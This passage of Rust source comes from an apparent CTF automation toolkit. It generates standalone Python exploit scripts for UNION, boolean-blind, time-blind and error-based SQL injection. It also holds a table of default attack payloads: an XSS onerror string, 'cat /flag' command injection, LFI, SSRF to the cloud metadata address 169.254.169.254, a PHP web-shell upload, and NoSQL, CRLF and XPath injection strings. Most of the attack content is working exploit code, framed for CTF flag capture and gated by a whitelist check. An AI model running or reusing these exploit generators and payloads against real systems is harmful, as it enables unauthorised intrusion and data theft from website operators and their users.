                    },
                ]);
                if options.len() < 2 {
                    return SqliOutcome::Done { message: "报错探测后预设分支已尝试完，可手动调整参数".into() };
                }
                self.build_decision("after_err_payload", "err_payload", "报错注入探测完成", "err_payload 未直接产出 flag，选择下一步路线", options)
            }
            "err_extract" => {
                let reason = format!("方案「{label}」err_extract 未取到 flag（状态 {}）", rec.status);
                if chain == "sqli_time" {
                    self.decision_time_no_flag(&reason)
                } else {
                    self.decision_bool_no_flag(&reason)
                }
            }
            _ => SqliOutcome::Done {
                message: format!("方案「{label}」执行完成但未命中 flag，可手动调整参数或换用其它漏洞链"),
            },
        }
    }

    // ------------------------------------------------------------------
    // 单步执行封装（统一把策略拦截/错误转成 SqliOutcome）
    // ------------------------------------------------------------------

    pub(crate) fn run_step(&mut self, tool_id: &str, overrides: Map<String, Value>) -> Result<RunRecord, SqliOutcome> {
        // QA M1：一把梭全局墙钟预算（Plan 模式由 PlanBudget 负责）
        if self.ws.plan.is_none() {
            if let Some(dl) = self.run_deadline {
                if Instant::now() >= dl {
                    return Err(self.wall_budget_decision());
                }
            }
        }
        // beta2 Plan 引擎：每次工具请求前检查预算，超过则停下让用户选继续/收窄
        if let Some(out) = self.plan_before_request(tool_id) {
            return Err(out);
        }
        match self.runner.run_tool(&mut self.ws, tool_id, &overrides) {
            Ok(r) => {
                if let Some(flag) = &r.flag {
                    let _ = flag;
                }
                self.plan_after_request(&r);
                if self.ws.plan.is_none() {
                    if let Some(dl) = self.run_deadline {
                        if Instant::now() >= dl {
                            return Err(self.wall_budget_decision());
                        }
                    }
                }
                // QA M1：传输层网络错误（连接拒绝/超时/DNS/不可达）单独给网络类分支，不与“扫描未命中”混淆
                if let Some(kind) = network_error_of(&r) {
                    if let Some(out) = self.network_pause_if_needed(kind, &r) {
                        return Err(out);
                    }
                }
                Ok(r)
            }
            Err(RunnerError::PolicyBlocked(d)) => Err(SqliOutcome::NeedsAuth {
                auth: d,
                message: "该操作超出当前白名单授权范围，请先确认后再继续".into(),
            }),
            Err(e) => Err(SqliOutcome::Failed {
                message: format!("执行 {tool_id} 出错：{e}"),
            }),
        }
    }

    // ------------------------------------------------------------------
    // 导出 exp.py / writeup / zip
    // ------------------------------------------------------------------

    /// 根据本次一把梭实际成功的提取记录，生成可直接运行的独立 exp.py（写入 scripts/exp.py）。
    pub fn export_sqli_exp(&mut self) -> Result<PathBuf, String> {
        let facts = &self.ws.facts;
        let url = facts.get("target.url").unwrap_or("").to_string();
        if url.is_empty() {
            return Err("当前黑板上没有 target.url，无法导出 exp.py".into());
        }
        let param = facts.get("target.param").unwrap_or("id").to_string();
        let base = facts.get("target.base").unwrap_or("1").to_string();
        let quote = facts.get("target.quote").unwrap_or("'").to_string();
        let comment = facts.get("target.comment").unwrap_or("-- -").to_string();
        let cols = facts.get("sqli.columns").unwrap_or("3").to_string();
        let pos = facts.get("sqli.echo_col").unwrap_or("1").to_string();

        // 优先采用实际成功过的 union_extract data 记录里的 table/column
        let mut out_table = facts.get("sqli.flag_table").unwrap_or("").to_string();
        let mut out_column = facts.get("sqli.flag_column").unwrap_or("").to_string();
        for a in self.ws.actions.iter().rev() {
            if a.tool == "union_extract"
                && a.status == "ok"
                && a.resolved_args.get("what").map(|s| s == "data").unwrap_or(false)
                && a.flag.is_some()
            {
                if let Some(t) = a.resolved_args.get("table") {
                    out_table = t.clone();
                }
                if let Some(c) = a.resolved_args.get("column") {
                    out_column = c.clone();
                }
                break;
            }
        }
        if out_table.is_empty() || out_column.is_empty() {
            out_table = "users".into();
            out_column = "flag".into();
        }

        let code = format!(
            r#"#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CTFkit 2.0 beta2 导出的 SQLi 复现脚本（可自由修改后运行）。
默认复现 UNION 注入提取 {table}.{column} 的请求；也可以用命令行覆盖：
    python exp.py
    python exp.py --table secrets --column value
"""
import argparse
import re
import urllib.parse
import urllib.request

URL = {url:?}
PARAM = {param:?}
BASE = {base:?}
QUOTE = {quote:?}
COMMENT = {comment:?}
COLS = {cols}
POS = {pos}
TABLE = {table:?}
COLUMN = {column:?}
FLAG_RE = re.compile(r"(?i)(?:picoctf|sun|flag|ctf|key|nssctf|isctf|dasctf|ctfhub){{[^}}\r\n]{{1,200}}}}")


def build_inject_url(table=TABLE, column=COLUMN, sql=None):
    """复刻 CTFkit web/sqli_common.build_inject_url 的拼装方式。"""
    if sql:
        expr = sql if sql.strip().startswith("(") else "(" + sql.strip() + ")"
    else:
        expr = "(SELECT %s FROM %s LIMIT 1)" % (column, table)
    fillers = ["NULL"] * COLS
    fillers[POS - 1] = expr
    payload = " UNION SELECT " + ",".join(fillers)
    u = urllib.parse.urlparse(URL)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    qs[PARAM] = [BASE + QUOTE + " AND 1=2 " + payload + COMMENT]
    return u._replace(query=urllib.parse.urlencode(qs, doseq=True)).geturl()


def main():
    ap = argparse.ArgumentParser(description="CTFkit SQLi 复现脚本")
    ap.add_argument("--table", default=TABLE)
    ap.add_argument("--column", default=COLUMN)
    ap.add_argument("--sql", help="自定义子查询，例如 \"(SELECT value FROM secrets LIMIT 1)\"")
    a = ap.parse_args()
    target = build_inject_url(a.table, a.column, a.sql)
    print("[*] 请求:", target)
    req = urllib.request.Request(target, headers={{"User-Agent": "CTFkit-exp/2.0"}})
    with urllib.request.urlopen(req, timeout=10) as r:
        body = r.read().decode("utf-8", "ignore")
    flags = []
    for m in FLAG_RE.finditer(body):
        if m.group(0) not in flags:
            flags.append(m.group(0))
    if flags:
        for f in flags:
            print("[+] FLAG:", f)
    else:
        print("[-] 响应中未匹配到 flag，长度", len(body))
        print(body[:800])


if __name__ == "__main__":
    main()
"#,
            table = out_table,
            column = out_column,
            url = url,
            param = param,
            base = base,
            quote = quote,
            comment = comment,
            cols = cols.parse::<u32>().unwrap_or(3),
            pos = pos.parse::<u32>().unwrap_or(1),
        );

        let path = self.ws.root.join("scripts").join("exp.py");
        if let Some(p) = path.parent() {
            std::fs::create_dir_all(p).map_err(|e| e.to_string())?;
        }
        std::fs::write(&path, &code).map_err(|e| e.to_string())?;
        self.ws.register_artifact("scripts/exp.py", "export");
        self.ws.facts.set("export.exp", "scripts/exp.py", "export");
        self.ws.save_state()?;
        self.exp_path = Some(path.clone());
        Ok(path)
    }

    /// beta2：按当前链自动选择导出方式（SQLi UNION / 布尔盲注 / 时间盲注 / 报错注入 / Web 单次或多次请求复现）。
    pub fn export_exp(&mut self) -> Result<PathBuf, String> {
        let chain = self.active_chain.clone().unwrap_or_else(|| {
            self.ws
                .facts
                .get("web.chain")
                .map(|s| s.to_string())
                .unwrap_or_else(|| "sqli".into())
        });
        match chain.as_str() {
            "sqli_bool" => self.export_bool_exp(),
            "sqli_time" => self.export_time_exp(),
            "sqli_err" => self.export_err_exp(),
            "sqli" => self.export_sqli_exp(),
            _ => self.export_request_exp(&chain),
        }
    }

    fn write_exp_artifact(&mut self, code: &str) -> Result<PathBuf, String> {
        let path = self.ws.root.join("scripts").join("exp.py");
        if let Some(p) = path.parent() {
            std::fs::create_dir_all(p).map_err(|e| e.to_string())?;
        }
        std::fs::write(&path, code).map_err(|e| e.to_string())?;
        self.ws.register_artifact("scripts/exp.py", "export");
        self.ws.facts.set("export.exp", "scripts/exp.py", "export");
        self.ws.save_state()?;
        self.exp_path = Some(path.clone());
        Ok(path)
    }

    fn py_str(v: &str) -> String {
        serde_json::to_string(v).unwrap_or_else(|_| "\"\"".into())
    }

    fn export_bool_exp(&mut self) -> Result<PathBuf, String> {
        let f = &self.ws.facts;
        let url = f.get("target.url").unwrap_or("").to_string();
        if url.is_empty() {
            return Err("当前黑板上没有 target.url，无法导出 exp.py".into());
        }
        let param = f.get("target.param").unwrap_or("id").to_string();
        let base = f.get("target.base").unwrap_or("1").to_string();
        let quote = f.get("target.quote").unwrap_or("").to_string();
        let comment = f.get("target.comment").unwrap_or("-- -").to_string();
        let mut sql = "(SELECT flag FROM users LIMIT 1)".to_string();
        let mut true_expr = "1=1".to_string();
        let mut false_expr = "1=2".to_string();
        for a in self.ws.actions.iter().rev() {
            if a.tool == "bool_engine" {
                if let Some(v) = a.resolved_args.get("sql") {
                    if !v.is_empty() {
                        sql = v.clone();
                    }
                }
                if let Some(v) = a.resolved_args.get("true") {
                    if !v.is_empty() {
                        true_expr = v.clone();
                    }
                }
                if let Some(v) = a.resolved_args.get("false") {
                    if !v.is_empty() {
                        false_expr = v.clone();
                    }
                }
                break;
            }
        }
        let tpl = r#"#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CTFkit 2.0-beta2 导出的布尔盲注复现脚本（独立运行，只依赖标准库）。"""
import re
import sys
import urllib.parse
import urllib.request

URL = __URL__
PARAM = __PARAM__
BASE = __BASE__
QUOTE = __QUOTE__
COMMENT = __COMMENT__
SQL = __SQL__
TRUE_COND = __TRUE__
FALSE_COND = __FALSE__
FLAG_RE = re.compile(r"(?i)(?:picoctf|sun|flag|ctf|key|nssctf|isctf|dasctf|ctfhub|sctf|suctf|n1ctf|lilctf|newstar|buaa|hgame|geek|nctf|sekaictf|buckeye)\{[^}\r\n]{1,200}\}")


def inject(cond):
    p = urllib.parse.urlsplit(URL)
    pairs = urllib.parse.parse_qsl(p.query, keep_blank_values=True)
    val = (BASE or "1") + QUOTE + " AND " + cond + COMMENT
    out, hit = [], False
    for k, v in pairs:
        if k == PARAM:
            out.append((k, val)); hit = True
        else:
            out.append((k, v))
    if not hit:
        out.append((PARAM, val))
    return urllib.parse.urlunsplit((p.scheme, p.netloc, p.path, urllib.parse.urlencode(out), p.fragment))


def get(cond):
    try:
        with urllib.request.urlopen(inject(cond), timeout=15) as r:
            return r.read().decode("utf-8", "replace")
    except Exception as e:
        return ""


T = get(TRUE_COND)
F = get(FALSE_COND)
if T == F:
    sys.exit("[!] 真/假响应相同（判据失效）：请检查 QUOTE / COMMENT / 目标是否仍可访问")


def ask(cond):
    return get(cond) == T


def length_of(sql):
    lo, hi = 0, 120
    while lo < hi:
        mid = (lo + hi) // 2
        if ask("length(%s) > %d" % (sql, mid)):
            lo = mid + 1
        else:
            hi = mid
    return lo


def char_at(sql, i):
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        q = "'" + chr(mid).replace("'", "''") + "'"
        if ask("substr(%s,%d,1) > %s" % (sql, i, q)):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)


def main():
    sql = SQL if SQL.startswith("(") else "(" + SQL + ")"
    n = length_of(sql)
    print("[*] 长度 =", n)
    if n <= 0:
        sys.exit("[-] 取到空值：检查表名/列名")
    out = "".join(char_at(sql, i) for i in range(1, n + 1))
    print("[*] 结果:", out)
    m = FLAG_RE.search(out)
    if m:
        print("[+] FLAG:", m.group(0))
    else:
        print("[-] 结果未匹配 flag 正则")


if __name__ == "__main__":
    main()
"#;
        let out = tpl
            .replace("__URL__", &Self::py_str(&url))
            .replace("__PARAM__", &Self::py_str(&param))
            .replace("__BASE__", &Self::py_str(&base))
            .replace("__QUOTE__", &Self::py_str(&quote))
            .replace("__COMMENT__", &Self::py_str(&comment))
            .replace("__SQL__", &Self::py_str(&sql))
            .replace("__TRUE__", &Self::py_str(&true_expr))
            .replace("__FALSE__", &Self::py_str(&false_expr));
        self.write_exp_artifact(&out)
    }

    fn export_time_exp(&mut self) -> Result<PathBuf, String> {
        let f = &self.ws.facts;
        let url = f.get("target.url").unwrap_or("").to_string();
        if url.is_empty() {
            return Err("当前黑板上没有 target.url，无法导出 exp.py".into());
        }
        let param = f.get("target.param").unwrap_or("id").to_string();
        let base = f.get("target.base").unwrap_or("1").to_string();
        let quote = f.get("target.quote").unwrap_or("").to_string();
        let comment = f.get("target.comment").unwrap_or("-- -").to_string();
        let sleep_text = f.get("sqli.time_sleep").unwrap_or("sleep(1)").to_string();
        let threshold: f64 = f
            .get("sqli.time_threshold")
            .and_then(|s| s.parse::<f64>().ok())
            .unwrap_or(2.0);
        let mut sql = "(SELECT flag FROM users LIMIT 1)".to_string();
        for a in self.ws.actions.iter().rev() {
            if a.tool == "time_engine" {
                if let Some(v) = a.resolved_args.get("sql") {
                    if !v.is_empty() {
                        sql = v.clone();
                    }
                }
                break;
            }
        }
        let tpl = r#"#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CTFkit 2.0-beta2 导出的时间盲注复现脚本（独立运行，只依赖标准库）。"""
import re
import sys
import time
import urllib.parse
import urllib.request

URL = __URL__
PARAM = __PARAM__
BASE = __BASE__
QUOTE = __QUOTE__
COMMENT = __COMMENT__
SQL = __SQL__
SLEEP_TEXT = __SLEEP__
THRESHOLD = __THRESHOLD__
FLAG_RE = re.compile(r"(?i)(?:picoctf|sun|flag|ctf|key|nssctf|isctf|dasctf|ctfhub|sctf|suctf|n1ctf|lilctf|newstar|buaa|hgame|geek|nctf|sekaictf|buckeye)\{[^}\r\n]{1,200}\}")


def inject(payload):
    p = urllib.parse.urlsplit(URL)
    pairs = urllib.parse.parse_qsl(p.query, keep_blank_values=True)
    val = (BASE or "1") + QUOTE + " AND " + payload + COMMENT
    out, hit = [], False
    for k, v in pairs:
        if k == PARAM:
            out.append((k, val)); hit = True
        else:
            out.append((k, v))
    if not hit:
        out.append((PARAM, val))
    return urllib.parse.urlunsplit((p.scheme, p.netloc, p.path, urllib.parse.urlencode(out), p.fragment))


def ask(cond):
    url = inject(cond + " AND " + SLEEP_TEXT)
    t0 = time.time()
    try:
        with urllib.request.urlopen(url, timeout=30) as r:
            r.read()
    except Exception:
        pass
    return (time.time() - t0) > THRESHOLD


def length_of(sql):
    lo, hi = 0, 120
    while lo < hi:
        mid = (lo + hi) // 2
        if ask("length(%s) > %d" % (sql, mid)):
            lo = mid + 1
        else:
            hi = mid
    return lo


def char_at(sql, i):
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        q = "'" + chr(mid).replace("'", "''") + "'"
        if ask("substr(%s,%d,1) > %s" % (sql, i, q)):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)


def main():
    sql = SQL if SQL.startswith("(") else "(" + SQL + ")"
    n = length_of(sql)
    print("[*] 长度 =", n)
    if n <= 0:
        sys.exit("[-] 取到空值：检查表名/列名/sleep 是否生效")
    out = "".join(char_at(sql, i) for i in range(1, n + 1))
    print("[*] 结果:", out)
    m = FLAG_RE.search(out)
    if m:
        print("[+] FLAG:", m.group(0))
    else:
        print("[-] 结果未匹配 flag 正则")


if __name__ == "__main__":
    main()
"#;
        let out = tpl
            .replace("__URL__", &Self::py_str(&url))
            .replace("__PARAM__", &Self::py_str(&param))
            .replace("__BASE__", &Self::py_str(&base))
            .replace("__QUOTE__", &Self::py_str(&quote))
            .replace("__COMMENT__", &Self::py_str(&comment))
            .replace("__SQL__", &Self::py_str(&sql))
            .replace("__SLEEP__", &Self::py_str(&sleep_text))
            .replace("__THRESHOLD__", &format!("{threshold}"));
        self.write_exp_artifact(&out)
    }

    fn export_err_exp(&mut self) -> Result<PathBuf, String> {
        let f = &self.ws.facts;
        let url = f.get("target.url").unwrap_or("").to_string();
        if url.is_empty() {
            return Err("当前黑板上没有 target.url，无法导出 exp.py".into());
        }
        let param = f.get("target.param").unwrap_or("id").to_string();
        let base = f.get("target.base").unwrap_or("1").to_string();
        let quote = f.get("target.quote").unwrap_or("").to_string();
        let comment = f.get("target.comment").unwrap_or("-- -").to_string();
        let raw_func = f.get("sqli.err_func").unwrap_or("").to_string();
        let mut func = normalize_err_func(&raw_func).unwrap_or("extractvalue").to_string();
        let mut sql = "(SELECT flag FROM users LIMIT 1)".to_string();
        for a in self.ws.actions.iter().rev() {
            if a.tool == "err_extract" {
                if let Some(v) = a.resolved_args.get("sql") {
                    if !v.trim().is_empty() {
                        sql = v.clone();
                    }
                }
                if let Some(v) = a.resolved_args.get("func") {
                    if let Some(n) = normalize_err_func(v) {
                        func = n.to_string();
                    }
                }
                break;
            }
        }
        let tpl = r#"#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CTFkit 2.0 rc1 导出的报错注入复现脚本（独立运行，只依赖标准库）。"""
import re
import sys
import urllib.parse
import urllib.request

URL = __URL__
PARAM = __PARAM__
BASE = __BASE__
QUOTE = __QUOTE__
COMMENT = __COMMENT__
SQL = __SQL__
FUNC = __FUNC__
SLICE = 30
MAX_CHARS = 600
FLAG_RE = re.compile(r"(?i)(?:picoctf|sun|flag|ctf|key|nssctf|isctf|dasctf|ctfhub|sctf|suctf|n1ctf|lilctf|newstar|buaa|hgame|geek|nctf|sekaictf|buckeye)\{[^}\r\n]{1,200}\}")
TEMPLATES = {
    "extractvalue": "extractvalue(1,concat(0x7e,({sub})))",
    "updatexml": "updatexml(1,concat(0x7e,({sub})),1)",
    "exp": "exp(~(select * from(select {sub})a))",
    "geometrycollection": "geometrycollection((select * from(select {sub})a))",
}
PICK = re.compile(r"~([^~'<\n]*)")


def inject(payload):
    p = urllib.parse.urlsplit(URL)
    pairs = urllib.parse.parse_qsl(p.query, keep_blank_values=True)
    val = (BASE or "1") + QUOTE + " AND " + payload + COMMENT
    out, hit = [], False
    for k, v in pairs:
        if k == PARAM:
            out.append((k, val)); hit = True
        else:
            out.append((k, v))
    if not hit:
        out.append((PARAM, val))
    return urllib.parse.urlunsplit((p.scheme, p.netloc, p.path, urllib.parse.urlencode(out), p.fragment))


def fetch_part(pos):
    sub = "substr(%s,%d,%d)" % (SQL, pos, SLICE)
    payload = TEMPLATES[FUNC].format(sub=sub)
    req = urllib.request.Request(inject(payload), headers={"User-Agent": "CTFkit-exp/2.0"})
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            body = r.read().decode("utf-8", "replace")
    except Exception:
        return None
    m = PICK.search(body)
    return m.group(1) if m else None


def main():
    sql = SQL if SQL.strip().startswith("(") else "(" + SQL.strip() + ")"
    parts, pos = [], 0
    while pos < MAX_CHARS:
        part = fetch_part(pos + 1)
        if part is None or not part:
            break
        parts.append(part)
        print("[*] %d: %s" % (pos + 1, part))
        if len(part) < SLICE:
            break
        pos += SLICE
    out = "".join(parts)
    if not out:
        sys.exit("[-] 未取到报错回显：检查 FUNC / QUOTE / SQL / 目标是否仍可访问")
    print("[*] 结果:", out)
    m = FLAG_RE.search(out)
    if m:
        print("[+] FLAG:", m.group(0))
    else:
        print("[-] 结果未匹配 flag 正则")


if __name__ == "__main__":
    main()
"#;
        let sql_wrapped = if sql.trim_start().starts_with('(') {
            sql.clone()
        } else {
            format!("({})", sql.trim())
        };
        let out = tpl
            .replace("__URL__", &Self::py_str(&url))
            .replace("__PARAM__", &Self::py_str(&param))
            .replace("__BASE__", &Self::py_str(&base))
            .replace("__QUOTE__", &Self::py_str(&quote))
            .replace("__COMMENT__", &Self::py_str(&comment))
            .replace("__SQL__", &Self::py_str(&sql_wrapped))
            .replace("__FUNC__", &Self::py_str(&func));
        self.write_exp_artifact(&out)
    }

    fn export_request_exp(&mut self, chain: &str) -> Result<PathBuf, String> {
        // 找最近一次带 steps 的成功动作（优先命中 flag 的）
        let mut steps_json: Option<Value> = None;
        for a in self.ws.actions.iter().rev() {
            if let Some(j) = &a.json {
                if let Some(st) = j.get("steps").and_then(|v| v.as_array()) {
                    if !st.is_empty() && (a.flag.is_some() || steps_json.is_none()) {
                        steps_json = Some(Value::Array(st.clone()));
                        if a.flag.is_some() {
                            break;
                        }
                    }
                }
            }
        }
        let Some(steps) = steps_json else {
            return Err(format!("当前链 {chain} 还没有可复现的请求记录（先跑一次利用）"));
        };
        let steps_pretty = serde_json::to_string_pretty(&steps).unwrap_or_else(|_| "[]".into());
        let tpl = r#"#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CTFkit 2.0-beta2 导出的 Web 复现脚本（__CHAIN__）：按记录的请求步骤重放并抓 flag。"""
import json
import re
import urllib.error
import urllib.request

STEPS = __STEPS__
FLAG_RE = re.compile(r"(?i)(?:picoctf|sun|flag|ctf|key|nssctf|isctf|dasctf|ctfhub|sctf|suctf|n1ctf|lilctf|newstar|buaa|hgame|geek|nctf|sekaictf|buckeye)\{[^}\r\n]{1,200}\}")


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(_NoRedirect())


def fetch(step):
    url = step.get("url", "")
    method = (step.get("method") or "GET").upper()
    headers = dict(step.get("headers") or {})
    body = step.get("body") or ""
    data = None
    if method == "POST":
        data = body.encode("utf-8", "replace")
        if not any(k.lower() == "content-type" for k in headers):
            headers["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with OPENER.open(req, timeout=15) as r:
            return r.status, r.read().decode("utf-8", "replace"), dict(r.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), dict(e.headers or {})
    except Exception as e:
        return 0, "ERROR: %s" % e, {}


def main():
    flags = []
    for i, step in enumerate(STEPS, 1):
        print("[*] 步骤 %d: %s %s" % (i, step.get("method", "GET"), step.get("url", "")))
        status, text, headers = fetch(step)
        hay = text + "\n" + "\n".join("%s: %s" % (k, v) for k, v in headers.items())
        for m in FLAG_RE.finditer(hay):
            if m.group(0) not in flags:
                flags.append(m.group(0))
    if flags:
        for f in flags:
            print("[+] FLAG:", f)
    else:
        print("[-] 复现请求未匹配到 flag（目标可能已修复/环境变化）")


if __name__ == "__main__":
    main()
"#;
        let out = tpl
            .replace("__CHAIN__", chain)
            .replace("__STEPS__", &steps_pretty);
        self.write_exp_artifact(&out)
    }

    /// 读取工作区中任意文本文件（相对路径，防目录穿越）。
    pub fn read_workspace_file(&self, rel: &str) -> Result<String, String> {
        let p = self.safe_join(rel)?;
        std::fs::read_to_string(&p).map_err(|e| format!("读取 {rel} 失败: {e}"))
    }

    /// 写工作区文本文件（内置编辑器保存用，防目录穿越）。
    pub fn write_workspace_file(&mut self, rel: &str, content: &str) -> Result<PathBuf, String> {
        if rel.trim().is_empty() {
            return Err("文件名不能为空".into());
        }
        if content.trim().is_empty() {
            return Err("文件内容不能为空".into());
        }
        let p = self.safe_join(rel)?;
        if let Some(parent) = p.parent() {
            std::fs::create_dir_all(parent).map_err(|e| e.to_string())?;
        }
        std::fs::write(&p, content).map_err(|e| e.to_string())?;
        self.ws.register_artifact(rel, "editor");
        self.ws.save_state()?;
        Ok(p)
    }

    pub fn safe_join(&self, rel: &str) -> Result<PathBuf, String> {
        let rel = rel.replace('\\', "/");
        if rel.contains("..") || rel.starts_with('/') || rel.contains(':') {
            return Err(format!("非法路径: {rel}"));
        }
        Ok(self.ws.root.join(rel))
    }

    /// 校验一条文本里是否含 flag（给前端/测试用）。
    pub fn scan_flags(&self, text: &str) -> Vec<String> {
        extract_flags(text)
    }
}

// ============================================================
// beta2：Web 链配置表
// ============================================================

struct ChainSpec {
    id: &'static str,
    title: &'static str,
    scan: &'static str,
    exploit: &'static str,
    defaults: &'static [(&'static str, &'static str)],
    alt: &'static [(&'static str, &'static str)],
    rescan: &'static [(&'static str, &'static str)],
}

fn chain_spec(id: &str) -> ChainSpec {
    let specs: [ChainSpec; 11] = [
        ChainSpec {
            id: "xss", title: "XSS 跨站脚本", scan: "xss_scan", exploit: "xss_exploit",
            defaults: &[],
            alt: &[("payload", "<img src=x onerror=document.cookie>")],
            rescan: &[("all-params", "true")],
        },
        ChainSpec {
            id: "ssti", title: "SSTI 模板注入", scan: "ssti_scan", exploit: "ssti_exploit",
            defaults: &[],
            alt: &[("payload", "{{flag}}")],
            rescan: &[("all-params", "true")],
        },
        ChainSpec {
            id: "cmd", title: "命令注入", scan: "cmd_inject", exploit: "cmd_exploit",
            defaults: &[("cmd", "cat /flag")],
            alt: &[("cmd", "cat /flag")],
            rescan: &[("all-params", "true")],
        },
        ChainSpec {
            id: "lfi", title: "路径穿越/LFI", scan: "traversal_scan", exploit: "lfi_exploit",
            defaults: &[("file", "/flag")],
            alt: &[("file", "/flag")],
            rescan: &[("all-params", "true")],
        },
        ChainSpec {
            id: "ssrf", title: "SSRF", scan: "ssrf_scan", exploit: "ssrf_exploit",
            defaults: &[("target", "169.254.169.254/latest/user-data")],
            alt: &[("target", "169.254.169.254/latest/user-data")],
            rescan: &[("all-params", "true")],
        },
        ChainSpec {
            id: "xxe", title: "XXE", scan: "xxe_scan", exploit: "xxe_exploit",
            defaults: &[("file", "/flag")],
            alt: &[("file", "/flag")],
            rescan: &[("all-params", "true")],
        },
        ChainSpec {
            id: "upload", title: "任意文件上传", scan: "upload_scan", exploit: "upload_exploit",
            defaults: &[("filename", "shell.php"), ("cmd", "cat /flag")],
            alt: &[("filename", "shell2.php"), ("cmd", "cat /flag")],
            rescan: &[("filename", "probe2.php")],
        },
        ChainSpec {
            id: "noalnum", title: "无字母数字 RCE", scan: "noalnum_scan", exploit: "noalnum_exploit",
            defaults: &[("cmd", "cat /flag")],
            alt: &[("cmd", "cat /flag")],
            rescan: &[("param", "code")],
        },
        ChainSpec {
            id: "nosql", title: "NoSQL 注入绕过", scan: "nosql_scan", exploit: "nosql_exploit",
            defaults: &[],
            alt: &[("payload", "{\"$regex\":\".*\"}")],
            rescan: &[("param", "user")],
        },
        ChainSpec {
            id: "crlf", title: "CRLF 响应头注入", scan: "crlf_scan", exploit: "crlf_exploit",
            defaults: &[],
            alt: &[("payload", "%250d%250aX-Boss: 1%0d%0aX-Injected: W7XK")],
            rescan: &[("all-params", "true")],
        },
        ChainSpec {
            id: "hdr", title: "HDR · LDAP/XPath 注入", scan: "hdr_scan", exploit: "hdr_exploit",
            defaults: &[],
            alt: &[("kind", "xpath"), ("payload", "' or '1'='1")],
            rescan: &[("all-params", "true")],
        },
    ];
    specs
        .into_iter()
        .find(|s| s.id == id)
        .unwrap_or_else(|| ChainSpec {
            id: "ssti", title: "Web", scan: "ssti_scan", exploit: "ssti_exploit",
            defaults: &[], alt: &[], rescan: &[("all-params", "true")],
        })
}

fn normalize_err_func(tag: &str) -> Option<&'static str> {
    let t = tag.trim().to_ascii_lowercase();
    if t.is_empty() || t == "auto" {
        return None;
    }
    for f in ["extractvalue", "updatexml", "exp", "geometrycollection"] {
        if t == f || t.ends_with(f) || t.contains(f) {
            return Some(f);
        }
    }
    None
}

fn pairs_to_overrides(pairs: &[(&str, &str)]) -> Map<String, Value> {
    let mut m = Map::new();
    for (k, v) in pairs {
        m.insert((*k).to_string(), Value::String((*v).to_string()));
    }
    m
}

/// 扫描工具是否命中：老扫描 JSON 被包装为 {"rows":[...]}；新扫描对象带 ok/payload。
pub(crate) fn scan_hit(rec: &RunRecord) -> bool {
    let Some(j) = &rec.json else { return false };
    if let Some(rows) = j.get("rows").and_then(|v| v.as_array()) {
        return !rows.is_empty();
    }
    if let Some(arr) = j.as_array() {
        return !arr.is_empty();
    }
    // 注意：不能仅凭 payload 字段非空判命中——upload_scan / noalnum_scan 等即使未命中也会回显探测载荷。
    if j.get("ok").and_then(|v| v.as_bool()) == Some(true) {
        return true;
    }
    if j.get("found").and_then(|v| v.as_bool()) == Some(true)
        || j.get("hit").and_then(|v| v.as_bool()) == Some(true)
    {
        return true;
    }
    j.get("flag").and_then(|v| v.as_str()).map(|s| !s.is_empty()).unwrap_or(false)
}
